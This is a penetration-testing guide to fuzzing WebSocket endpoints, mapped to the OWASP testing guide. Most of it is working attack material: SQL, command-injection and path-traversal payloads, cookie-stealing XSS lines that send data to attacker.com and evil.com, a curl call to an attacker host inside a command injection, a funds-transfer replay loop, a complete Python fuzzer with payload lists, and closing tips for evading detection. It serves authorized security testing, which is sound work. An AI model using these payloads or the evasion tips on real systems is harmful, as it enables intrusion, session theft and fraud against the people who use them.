# WebSocket Fuzzing

> **OWASP Mapping:** WSTG-CLNT-10 — Testing WebSockets
> **OWASP Top 10:** A03:2021 Injection
> **CWE:** CWE-20 (Improper Input Validation)
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

WebSocket connections provide full-duplex communication between client and server over a single persistent TCP connection. While HTTP request/response cycles are well-understood from a security testing perspective, WebSocket message streams often receive less scrutiny. Many applications implement custom protocols over WebSockets with inconsistent input validation, making them fertile ground for injection attacks, authentication bypasses, and logic flaws.

WebSocket fuzzing requires different tooling and methodology than HTTP fuzzing. Messages flow bidirectionally over a persistent connection, there is no standard request/response pairing, and the message format varies from simple JSON to complex binary protocols. Testers must first understand the message format, then apply targeted fuzzing to individual fields within that format.

The low detection risk comes from WebSocket traffic often being exempt from WAF inspection, logging being incomplete compared to HTTP, and the persistent connection nature making traffic analysis harder.

---

## Technical Deep-Dive

### WebSocket Protocol Fundamentals

**Handshake:** WebSocket connections begin with an HTTP Upgrade request:

```http
GET /ws/chat HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.com
```

Server response:

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

**Frame opcodes:**

| Opcode | Type | Description |
|--------|------|-------------|
| 0x0 | Continuation | Continuation of a fragmented message |
| 0x1 | Text | UTF-8 text data |
| 0x2 | Binary | Binary data |
| 0x8 | Close | Connection close |
| 0x9 | Ping | Heartbeat request |
| 0xA | Pong | Heartbeat response |

### Message Format Analysis

Before fuzzing, identify the message format by intercepting WebSocket traffic:

**JSON messages (most common):**

```json
{"action": "sendMessage", "room": "general", "content": "Hello", "timestamp": 1709900000}
{"action": "getUsers", "room": "general"}
{"action": "subscribe", "channel": "notifications", "token": "eyJ..."}
```

**Delimited text protocols:**

```
MSG|general|Hello|1709900000
CMD|JOIN|general
CMD|LEAVE|general
```

**Binary protocols (protobuf, MessagePack, BSON):**

```
# Identify by inspecting raw bytes in Burp WebSocket history
# Binary messages typically start with specific magic bytes:
# Protobuf: field tags (variable length)
# MessagePack: type markers (0x80-0x9f for maps, 0x90-0x9f for arrays)
# BSON: 4-byte little-endian length prefix
```

**Analysis approach:**
1. Open Burp Proxy, navigate to the application's WebSocket feature
2. Check WebSocket history tab (Proxy > WebSocket history)
3. Identify message patterns: structure, field names, data types
4. Map each field to its purpose (authentication, data, control)
5. Note which messages are client-to-server vs server-to-client

### Message Field Fuzzing

#### JSON WebSocket Fuzzing

Treat each JSON field like an HTTP parameter and fuzz individually:

```json
// Original message
{"action": "search", "query": "laptop", "page": 1, "limit": 10}

// SQLi in query field
{"action": "search", "query": "' OR 1=1--", "page": 1, "limit": 10}
{"action": "search", "query": "' UNION SELECT 1,2,3--", "page": 1, "limit": 10}
{"action": "search", "query": "1' AND SLEEP(5)--", "page": 1, "limit": 10}

// XSS in content field (stored via WebSocket, reflected to other users)
{"action": "sendMessage", "content": "<script>alert(document.cookie)</script>"}
{"action": "sendMessage", "content": "<img src=x onerror=alert(1)>"}

// Command injection
{"action": "ping", "host": "127.0.0.1; cat /etc/passwd"}
{"action": "ping", "host": "$(whoami)"}
{"action": "ping", "host": "`id`"}

// SSTI (Server-Side Template Injection)
{"action": "render", "template": "{{7*7}}"}
{"action": "render", "template": "${7*7}"}

// Path traversal
{"action": "readFile", "path": "../../../etc/passwd"}
{"action": "readFile", "path": "....//....//....//etc/passwd"}

// Type confusion on numeric fields
{"action": "search", "query": "laptop", "page": "abc", "limit": -1}
{"action": "search", "query": "laptop", "page": 0, "limit": 999999}
{"action": "search", "query": "laptop", "page": null, "limit": true}
```

#### Binary WebSocket Fuzzing

For binary protocols, use mutation-based fuzzing:

```bash
# Capture a valid binary WebSocket message (save as binary file)
# Then use Radamsa for mutation
radamsa valid_message.bin > mutated_message.bin

# Generate multiple mutations
for i in $(seq 1 100); do
  radamsa valid_message.bin > mutations/msg_$i.bin
done
```

For protobuf messages:

```bash
# If you have the .proto file, use protoc to craft messages
protoc --encode=SearchRequest search.proto < input.txt > message.bin

# Without .proto, use pbtk (Protobuf Toolkit) to reverse-engineer
# the schema from captured messages
python3 -m pbtk extractors -o extracted_schemas captured_messages/
```

### Injection Payloads Through WebSocket Messages

WebSocket messages are frequently processed by backend code that is vulnerable to the same injection classes as HTTP parameters:

#### SQL Injection via WebSocket

```json
// Error-based
{"action": "getUser", "id": "1' AND 1=CONVERT(int,@@version)--"}

// Boolean-based blind
{"action": "getUser", "id": "1' AND 1=1--"}
{"action": "getUser", "id": "1' AND 1=2--"}

// Time-based blind
{"action": "getUser", "id": "1' AND SLEEP(5)--"}
{"action": "getUser", "id": "1'; WAITFOR DELAY '0:0:5'--"}

// UNION-based
{"action": "getUser", "id": "1' UNION SELECT username,password FROM users--"}
```

#### Stored XSS via WebSocket

WebSocket-delivered XSS is particularly dangerous because:
- Messages are often rendered in real-time to other connected users
- Content may bypass HTTP-focused WAF rules
- CSP may not apply to dynamically inserted WebSocket content

```json
{"action": "chat", "message": "<svg/onload=fetch('https://attacker.com/steal?c='+document.cookie)>"}
{"action": "updateProfile", "bio": "Normal text<script>new Image().src='https://evil.com/?c='+document.cookie</script>"}
{"action": "setNickname", "name": "user<img src=x onerror=alert(1)>"}
```

#### Command Injection via WebSocket

```json
{"action": "systemCheck", "target": "127.0.0.1 | id"}
{"action": "dnsLookup", "domain": "target.com; cat /etc/passwd"}
{"action": "trace", "host": "$(curl https://attacker.com/$(whoami))"}
```

### Opcode Fuzzing

Test server behavior with unexpected WebSocket frame types:

```python
import websocket
import struct

ws = websocket.WebSocket()
ws.connect("ws://target.com/ws")

# Send ping with payload
ws.ping("AAAA" * 100)

# Send pong without prior ping
ws.pong("unsolicited")

# Send close frame with invalid close code
# Valid codes: 1000-1003, 1007-1011
# Test with: 0, 1, 999, 1004, 1005, 1006, 1012-1015, 5000
close_frame = struct.pack("!H", 9999) + b"invalid close code"
ws.send(close_frame, opcode=0x8)

# Send continuation frame without initial frame
ws.send(b"orphan continuation", opcode=0x0)

# Send binary frame to text-only endpoint
ws.send(b"\x00\x01\x02\x03\xff\xfe", opcode=0x2)
```

### Authentication and Authorization Testing

#### Token in WebSocket URL

```bash
# If token is in the URL: ws://target.com/ws?token=JWT_HERE
# Test with: expired token, modified token, empty token, no token parameter
websocat "ws://target.com/ws?token="
websocat "ws://target.com/ws?token=invalid"
websocat "ws://target.com/ws"
```

#### Token in First Message

```json
// Many apps send auth as the first WebSocket message
// Test: connect without auth message, send data immediately
{"type": "auth", "token": "valid_jwt_here"}

// Test with invalid auth then proceed
{"type": "auth", "token": "invalid"}
{"type": "getData", "resource": "sensitive"}

// Test skipping auth entirely
{"type": "getData", "resource": "sensitive"}
```

#### Per-Message Authorization

```json
// Test accessing other users' resources
{"action": "viewMessage", "room": "private-room-456", "user_id": "other_user"}

// Test admin actions from regular user session
{"action": "deleteUser", "target_id": "victim_user"}
{"action": "adminPanel", "command": "listUsers"}

// IDOR via WebSocket
{"action": "getProfile", "id": 1}
{"action": "getProfile", "id": 2}    // Another user's profile
```

### Message Sequence Fuzzing

#### Out-of-Order Messages

```json
// Normal flow: auth -> subscribe -> message
// Test: message before auth
{"type": "message", "content": "hello"}  // sent before auth

// Test: subscribe before auth
{"type": "subscribe", "channel": "admin-alerts"}

// Test: duplicate auth messages
{"type": "auth", "token": "user_A_token"}
{"type": "auth", "token": "user_B_token"}
// Which session wins? Can user A see user B's data?
```

#### Replay Attacks

```bash
# Capture a legitimate message sequence, then replay
# Does the server detect replayed messages?
# Is there a nonce or timestamp check?

# Replay a funds transfer message
echo '{"action":"transfer","from":"attacker","to":"attacker","amount":100}' | \
  websocat ws://target.com/ws -H "Cookie: session=TOKEN"
# Send same message 100 times
for i in $(seq 1 100); do
  echo '{"action":"transfer","from":"attacker","to":"attacker","amount":100}' | \
    websocat ws://target.com/ws -H "Cookie: session=TOKEN"
done
```

#### Missing and Extra Fields

```json
// Original message
{"action": "updateProfile", "name": "John", "email": "john@example.com"}

// Missing required fields
{"action": "updateProfile"}
{"action": "updateProfile", "name": "John"}

// Extra unexpected fields
{"action": "updateProfile", "name": "John", "email": "j@e.com", "role": "admin"}
{"action": "updateProfile", "name": "John", "email": "j@e.com", "is_admin": true}
{"action": "updateProfile", "name": "John", "email": "j@e.com", "__proto__": {"admin": true}}
```

### Rate Limit Testing via WebSocket

WebSocket connections often bypass HTTP rate limiting:

```python
import websocket
import time
import json

ws = websocket.WebSocket()
ws.connect("ws://target.com/ws", cookie="session=TOKEN")

# Send 1000 messages rapidly
start = time.time()
for i in range(1000):
    ws.send(json.dumps({"action": "search", "query": f"test{i}"}))
    response = ws.recv()
elapsed = time.time() - start

print(f"Sent 1000 messages in {elapsed:.2f}s ({1000/elapsed:.0f} msg/sec)")
# Compare: HTTP endpoint may limit to 10 req/sec
# WebSocket may allow 1000+ msg/sec on the same functionality
```

### Binary Protocol Fuzzing

#### Protobuf Messages

```python
# If you can identify protobuf structure, create targeted mutations
# Common indicators: compact binary, no field names, varint encoding

# Install: pip install protobuf
# Decode without schema using blackboxprotobuf
import blackboxprotobuf

# Captured binary message (hex)
raw_message = bytes.fromhex("0a0548656c6c6f10011a03666f6f")
decoded, typedef = blackboxprotobuf.decode_message(raw_message)
print(f"Decoded: {decoded}")
print(f"Type definition: {typedef}")

# Modify and re-encode
decoded['1'] = b"' OR 1=1--"  # Inject into string field
modified = blackboxprotobuf.encode_message(decoded, typedef)
```

#### MessagePack Messages

```python
import msgpack
import websocket

ws = websocket.WebSocket()
ws.connect("ws://target.com/ws")

# Decode captured MessagePack message
captured = b'\x82\xa6action\xa6search\xa5query\xa6laptop'
decoded = msgpack.unpackb(captured, raw=False)
print(decoded)  # {'action': 'search', 'query': 'laptop'}

# Modify and send
decoded['query'] = "' OR 1=1--"
ws.send(msgpack.packb(decoded), opcode=0x2)
response = ws.recv()
```

### WebSocket Fuzzer Script

```python
#!/usr/bin/env python3
"""WebSocket fuzzer for JSON-based WebSocket endpoints."""

import asyncio
import json
import sys
import time
from typing import Optional

import websockets


# Payload categories
SQLI_PAYLOADS = [
    "' OR 1=1--", "' OR ''='", "1' AND SLEEP(5)--",
    "' UNION SELECT NULL--", "1; DROP TABLE users--",
    "admin'--", "' OR 1=1#", "') OR ('1'='1",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>", "javascript:alert(1)",
    "'><script>alert(1)</script>", "\"><img src=x onerror=alert(1)>",
]

TYPE_PAYLOADS = [
    None, True, False, 0, -1, 2147483647, 2147483648,
    [], {}, "", " ", "null", "undefined", "NaN",
    0.1, -0.1, 1e308, float('inf'),
]

TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd", "....//....//etc/passwd",
    "..\\..\\..\\windows\\win.ini", "%2e%2e%2f" * 5 + "etc/passwd",
]

CMDI_PAYLOADS = [
    "; id", "| id", "$(id)", "`id`",
    "; cat /etc/passwd", "| whoami", "&& id",
]


async def fuzz_field(uri: str, base_message: dict, field: str,
                     payloads: list, cookies: Optional[str] = None,
                     timeout: float = 5.0):
    """Fuzz a specific field in a WebSocket JSON message."""
    headers = {}
    if cookies:
        headers["Cookie"] = cookies

    results = []
    for payload in payloads:
        msg = base_message.copy()
        msg[field] = payload

        try:
            async with websockets.connect(uri, extra_headers=headers,
                                          open_timeout=timeout) as ws:
                start = time.time()
                await ws.send(json.dumps(msg))
                try:
                    response = await asyncio.wait_for(ws.recv(), timeout=timeout)
                    elapsed = time.time() - start
                except asyncio.TimeoutError:
                    elapsed = time.time() - start
                    response = "[TIMEOUT]"

                result = {
                    "field": field,
                    "payload": str(payload)[:80],
                    "response_length": len(response) if response != "[TIMEOUT]" else -1,
                    "response_time": round(elapsed, 3),
                    "response_preview": response[:200] if response != "[TIMEOUT]" else "[TIMEOUT]",
                    "interesting": False,
                }

                # Flag interesting responses
                if response == "[TIMEOUT]" and elapsed >= timeout * 0.9:
                    result["interesting"] = True
                    result["reason"] = "TIMEOUT (possible blind injection)"
                elif any(kw in response.lower() for kw in
                         ["error", "exception", "stack", "sql", "syntax",
                          "denied", "root:", "admin", "password"]):
                    result["interesting"] = True
                    result["reason"] = "Error keyword detected"

                results.append(result)
                status = "*" if result["interesting"] else " "
                print(f"  [{status}] {field}={str(payload)[:40]:40s} "
                      f"len={result['response_length']:>6} "
                      f"time={result['response_time']:.3f}s")

        except Exception as e:
            print(f"  [!] {field}={str(payload)[:40]:40s} ERROR: {e}")
            results.append({
                "field": field, "payload": str(payload)[:80],
                "error": str(e), "interesting": True,
                "reason": f"Connection error: {e}"
            })

    return results


async def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <ws://target/endpoint> [cookie_string]")
        print(f"Example: {sys.argv[0]} ws://target.com/ws 'session=abc123'")
        sys.exit(1)

    uri = sys.argv[1]
    cookies = sys.argv[2] if len(sys.argv) > 2 else None

    # Define the base message and fields to fuzz (customize per target)
    base_message = {
        "action": "search",
        "query": "test",
        "page": 1,
        "limit": 10,
    }

    fuzz_configs = [
        ("query", SQLI_PAYLOADS + XSS_PAYLOADS + CMDI_PAYLOADS),
        ("page", TYPE_PAYLOADS),
        ("limit", TYPE_PAYLOADS),
        ("action", ["admin", "debug", "test", "config", "shell", "eval", "exec"]),
    ]

    all_results = []
    print(f"Target: {uri}")
    print(f"Base message: {json.dumps(base_message)}")
    print(f"{'=' * 70}")

    for field, payloads in fuzz_configs:
        print(f"\nFuzzing field: {field} ({len(payloads)} payloads)")
        print(f"{'-' * 70}")
        results = await fuzz_field(uri, base_message, field, payloads, cookies)
        all_results.extend(results)

    # Summary
    interesting = [r for r in all_results if r.get("interesting")]
    print(f"\n{'=' * 70}")
    print(f"SUMMARY: {len(all_results)} tests, {len(interesting)} interesting")
    if interesting:
        print(f"\nInteresting findings:")
        for r in interesting:
            print(f"  - {r['field']}={r['payload'][:50]} -> {r.get('reason', 'N/A')}")


if __name__ == "__main__":
    asyncio.run(main())
```

**Usage:**

```bash
# Install dependency
pip install websockets

# Run against target
python3 ws_fuzzer.py ws://target.com/ws/chat "session=eyJ..."

# Customize base_message and fuzz_configs in the script for your target
```

### Burp Suite WebSocket Testing

**Intercepting WebSocket messages:**
1. Proxy > WebSocket history shows all WebSocket messages
2. Enable interception: Proxy > Intercept > toggle "Intercept WebSocket messages"
3. Modify messages in-flight before forwarding

**Repeater for WebSocket:**
1. Right-click a WebSocket message in history > "Send to Repeater"
2. Repeater opens in WebSocket mode with the connection
3. Modify the message and click "Send" to send modified version
4. View server response in the same tab

**Extensions for WebSocket testing:**
- **Automate** (BApp Store): Automate WebSocket message sending
- **WebSocket Turbo Intruder**: High-speed WebSocket fuzzing
- **SockPuppet**: Advanced WebSocket manipulation

### Tools

**websocat** -- Command-line WebSocket client:

```bash
# Connect and send messages interactively
websocat ws://target.com/ws

# Send a single message
echo '{"action":"test"}' | websocat ws://target.com/ws

# With custom headers
websocat ws://target.com/ws -H "Cookie: session=TOKEN"

# Connect through proxy (for Burp interception)
websocat --ws-c-uri=ws://target.com/ws - tcp:127.0.0.1:8080
```

**wscat** -- Node.js WebSocket client:

```bash
# Install
npm install -g wscat

# Connect
wscat -c ws://target.com/ws

# With headers
wscat -c ws://target.com/ws -H "Cookie: session=TOKEN"

# With subprotocol
wscat -c ws://target.com/ws -s "graphql-ws"
```

---

## Detection & Mitigation Awareness

WebSocket fuzzing has inherently low detection risk because:

- Many WAFs do not inspect WebSocket traffic after the initial HTTP upgrade
- WebSocket messages are not logged by default in most web servers
- Persistent connections mean no repeated TCP handshakes to trigger network IDS
- Binary WebSocket messages are opaque to most monitoring tools

**Detection mechanisms that do exist:**
- Application-level logging of WebSocket messages (custom implementation)
- WebSocket-aware WAFs (Cloudflare, AWS WAF with WebSocket support)
- Anomaly detection on message frequency and size patterns
- Backend error log monitoring (injection attempts causing exceptions)

**Evasion considerations:**
- Maintain realistic message timing (do not flood)
- Mimic normal client behavior (send auth first, subscribe to channels)
- Use the same message format as the legitimate client
- Test during business hours when WebSocket traffic is normal

---

## Cross-References

- [WebSocket Hijacking](../07-client-side-attacks/websocket-hijacking.md) -- Cross-site WebSocket hijacking (CSWSH) attacks
- [WebSocket Testing](../09-api-and-modern-stack/websocket-testing.md) -- Comprehensive WebSocket security testing methodology

---

## References

- OWASP WSTG-CLNT-10: https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/11-Client-side_Testing/10-Testing_WebSockets
- RFC 6455 (WebSocket Protocol): https://datatracker.ietf.org/doc/html/rfc6455
- websocat: https://github.com/vi/websocat
- wscat: https://github.com/websockets/wscat
- Radamsa: https://gitlab.com/akihe/radamsa
- blackboxprotobuf: https://github.com/nccgroup/blackboxprotobuf
- websockets (Python): https://github.com/python-websockets/websockets
- PortSwigger WebSocket Testing: https://portswigger.net/web-security/websockets
